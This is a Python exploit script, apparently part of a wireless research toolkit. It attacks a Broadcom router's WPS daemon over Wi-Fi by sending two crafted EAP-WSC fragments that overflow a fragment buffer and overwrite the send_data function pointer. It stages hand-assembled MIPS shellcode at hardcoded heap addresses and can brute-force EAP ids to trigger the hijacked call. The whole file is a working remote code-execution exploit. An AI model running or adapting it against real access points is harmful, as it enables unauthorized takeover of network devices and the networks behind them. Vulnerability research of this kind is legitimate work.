#!/usr/bin/env python3
"""Send_data hijack — place a pointer on the confirmed send_data field.

Layout (offsets from frags_received, confirmed live):
    +0x800 total_bytes_to_recv   +0x804 total_received
    +0x808 next_frag_to_send     +0x80C frag_size
    +0x818 flags                 +0x81C last_sent
    +0x830 mc_dev                +0x834 parse_msg
    +0x838 send_data             +0x83C eap_frag_threshold

Two fragments, zero filler:
  A  MF|LF, 1398 zero bytes        -> copy at frags+14, FACK id X
  B  MF, 696 bytes at frags+0x584  -> ends at 0x83B, writes:
       0x800 0x0000FFFF (keeps the LF guard from firing)
       0x808 0             (FRAGMENTING on, but frag_size 0 lets WPS_MSG through)
       0x80C 0
       0x838 <pointer>     (send_data)
     eap_frag_threshold at 0x83C is untouched. The trailing MF makes
     sendFACK() call the pointer; there is no FACK reply when it fires.

Requires a clean state (probe_reset + probe_state).
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_captures import LOGS_DIR, sink  # noqa: E402
from probe_dump import trigger_sweep  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
FRAGS_ADDR = 0x81f0cfac
MSG_TO_SEND = 0x81f0c7a8
SEND_DATA_ORIG = 0x80d77590
MAGIC_ADDR = FRAGS_ADDR + 0x824       # resent_count, survives the verification read
CODE_ADDR = FRAGS_ADDR + 16           # 4-byte aligned inside the payload copy
FRAG_B_START = 14 + FRAG_MAX          # 0x584

SHELLCODE = [
    0x3C081337,  # lui  t0, 0x1337
    0x3508C0DE,  # ori  t0, t0, 0xc0de
    0x3C0A81F0,  # lui  t2, 0x81f0
    0x354AD7D0,  # ori  t2, t2, 0xd7d0      (magic address: frags+0x824)
    0xAD480000,  # sw   t0, 0(t2)
    0x3C0D81F0,  # lui  t5, 0x81f0
    0x35ADCFAC,  # ori  t5, t5, 0xcfac      (frags_received)
    0xADA00800,  # sw   zero, 0x800(t5)     total_bytes = 0
    0xADA00804,  # sw   zero, 0x804(t5)     total_received = 0
    0xADA0080C,  # sw   zero, 0x80c(t5)     frag_size = 0
    0x3C0E81F0,  # lui  t6, 0x81f0
    0x35CEC7A8,  # ori  t6, t6, 0xc7a8      msg_to_send
    0xADAE0808,  # sw   t6, 0x808(t5)       next_frag = msg_to_send
    0x3C0B80D7,  # lui  t3, 0x80d7
    0x356B7590,  # ori  t3, t3, 0x7590      original send_data
    0x3C0C81F0,  # lui  t4, 0x81f0
    0x358CD7E4,  # ori  t4, t4, 0xd7e4      send_data field
    0xAD8B0000,  # sw   t3, 0(t4)           restore send_data
    0x03E00008,  # jr   ra
    0x00000000,  # nop
]
SHELLCODE_BYTES = b"".join(w.to_bytes(4, "big") for w in SHELLCODE)

# Bare return: no cache ops, no stores. If the daemon survives this, the core
# fetched and executed our bytes; if it dies, the CACHE instruction was not the
# killer and heap execution itself is refused (XI or stale I-cache).
STUB = [0x03E00008, 0x00000000]
STUB_BYTES = b"".join(w.to_bytes(4, "big") for w in STUB)
SEND_DATA_OFF = 0x838
FRAG_B_LEN = SEND_DATA_OFF + 4 - FRAG_B_START   # 696


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


async def await_fack(transport, expected_id: int, wait: float):
    deadline = time.monotonic() + wait
    while (remaining := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode == M.WSC_FRAG_ACK and not ev.eap.raw_wsc_attrs \
                and ev.eap.eap_id == (expected_id & 0xFF):
            return ev
    return None


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        identity_id, wsc_id, early = await enter_wps(transport, send)
        print(f"[*] wps session: identity={identity_id} start={wsc_id} early={describe(early) if early else None}")
        if early is not None or wsc_id is None:
            print("[-] no WPS session")
            return 1

        if args.stub:
            frag_a = bytearray(FRAG_MAX)
            frag_a[2:2 + len(STUB_BYTES)] = STUB_BYTES
            result = CODE_ADDR
            print(f"[*] bare jr ra stub at 0x{CODE_ADDR:x}, send_data <- 0x{result:x}")
        elif args.shellcode:
            frag_a = bytearray(FRAG_MAX)
            frag_a[2:2 + len(SHELLCODE_BYTES)] = SHELLCODE_BYTES
            result = CODE_ADDR
            print(f"[*] shellcode {len(SHELLCODE_BYTES)} bytes at 0x{CODE_ADDR:x}, "
                  f"send_data <- 0x{result:x}")
        else:
            frag_a = bytes(FRAG_MAX)
            result = args.pointer
        frag_b = bytearray(FRAG_B_LEN)
        frag_b[0x800 - FRAG_B_START:0x804 - FRAG_B_START] = _u32(0xFFFF)   # total_bytes
        frag_b[0x808 - FRAG_B_START:0x80C - FRAG_B_START] = _u32(0)        # next_frag
        frag_b[0x80C - FRAG_B_START:0x810 - FRAG_B_START] = _u32(0)        # frag_size
        frag_b[SEND_DATA_OFF - FRAG_B_START:SEND_DATA_OFF - FRAG_B_START + 4] = _u32(result)

        print(f"[*] send_data 0x{SEND_DATA_OFF:x} <- 0x{result:x}")
        print(f"[*] frag A {len(frag_a)} bytes at +14, frag B {len(frag_b)} bytes at +0x{FRAG_B_START:x}")

        fid = 0x55
        await send(_wsc(fid, frag_a, declared=0xFFFF, mf=True))
        ev = await await_fack(transport, (wsc_id + 1) & 0xFF, args.wait)
        print(f"[*] frag A: {describe(ev)}")
        if ev is None or ev.eap is None:
            print("[-] no FRAG_ACK for frag A; state was not clean")
            return 1

        transport.drain()
        await send(_wsc(ev.eap.eap_id, bytes(frag_b), mf=True))
        print("[*] frag B sent; waiting for the hijacked call")
        after = await await_fack(transport, (ev.eap.eap_id + 1) & 0xFF, args.wait)
        print(f"[=] after frag B: {describe(after)}")
        if after is None:
            print("[+] silence after frag B — consistent with a hijacked call; verify recovery separately")
            if args.trigger_sweep:
                # The pointer may be planted without the FACK path having run
                # it. Sweep ids and re-associate: any frame the daemon accepts
                # drives the callback, so brute force beats a computed id here.
                await trigger_sweep(
                    send, ev.eap.eap_id, wait=args.wait / 6, log=print,
                    reassoc=lambda: assoc.associate(attempts=2))
                after = await await_fack(transport, (ev.eap.eap_id + 1) & 0xFF, args.wait)
                print(f"[=] after sweep: {describe(after)}")
        else:
            print("[-] matching daemon reply; send_data was not taken")
        out = sink(f"hijack_{int(time.time())}.txt", where=LOGS_DIR)
        out.write_text(f"pointer=0x{result:x} after={describe(after)}\n")
        return 0 if after is None else 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="")
    parser.add_argument("--pointer", type=lambda s: int(s, 0), default=0x41414141)
    staged = parser.add_mutually_exclusive_group()
    staged.add_argument("--stub", action="store_true",
                        help="bare jr ra at the staged address; no cache ops")
    staged.add_argument("--shellcode", action="store_true",
                        help="stage the reset+magic MIPS stub in frags_received and jump to it")
    parser.add_argument("--wait", type=float, default=6.0)
    parser.add_argument("--trigger-sweep", action="store_true",
                        help="after frag B, fire a spread of EAP ids plus a "
                             "re-association to drive a planted callback whose "
                             "id we cannot predict")
    args = parser.parse_args()
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
